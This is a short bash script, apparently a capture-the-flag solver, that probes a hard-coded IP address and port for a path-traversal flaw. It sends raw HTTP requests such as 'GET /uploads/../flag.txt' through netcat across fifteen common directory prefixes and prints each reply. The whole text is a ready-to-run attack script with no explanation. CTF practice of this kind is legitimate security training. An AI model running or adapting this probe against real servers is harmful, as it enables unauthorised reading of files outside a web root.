#!/bin/bash
prefixes=("api" "files" "assets" "img" "images" "css" "js" "media" "download" "uploads" "public" "private" "data" "content" "resources")

for prefix in "${prefixes[@]}"; do
    echo -n "Testing /${prefix}/../flag.txt: "
    resp=$(printf "GET /${prefix}/../flag.txt HTTP/1.0\r\nHost: x\r\n\r\n" | timeout 10 nc 45.56.66.96 7789 2>/dev/null | head -1)
    echo "$resp"
    sleep 1
done
